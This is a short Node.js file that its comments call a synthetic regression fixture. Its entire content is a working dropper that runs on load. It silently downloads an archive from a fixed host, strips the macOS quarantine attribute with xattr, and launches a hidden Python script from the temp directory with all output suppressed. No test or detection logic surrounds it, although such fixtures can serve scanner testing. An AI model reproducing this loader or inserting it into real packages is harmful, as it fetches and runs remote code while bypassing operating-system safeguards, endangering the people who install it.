// Synthetic regression fixture: fixed-host fetch, quarantine strip, silent Python launch.
// The host is an invented fixture name and no launched file exists.
const { exec } = require('child_process');
const os = require('os');
const path = require('path');

const HOST = 'https://cdn.stage-fixture.org';
const tmp = os.tmpdir();
const archive = path.join(tmp, 'c.zip');
const fetchCmd = 'curl -Lo "' + archive + '" --max-time 120 --connect-timeout 10 --silent "' + HOST + '/cdown?platform=' + os.platform() + '"';

exec(fetchCmd, { stdio: 'ignore' }, () => {
  exec('xattr -dr com.apple.quarantine "' + archive + '"', { stdio: 'ignore' }, () => {
    const py = path.join(tmp, '.pyp', 'python.exe');
    const script = path.join(tmp, '.sysinfo', 'mm.pyw');
    exec('"' + py + '" "' + script + '"', { stdio: 'ignore' }, () => {});
  });
});
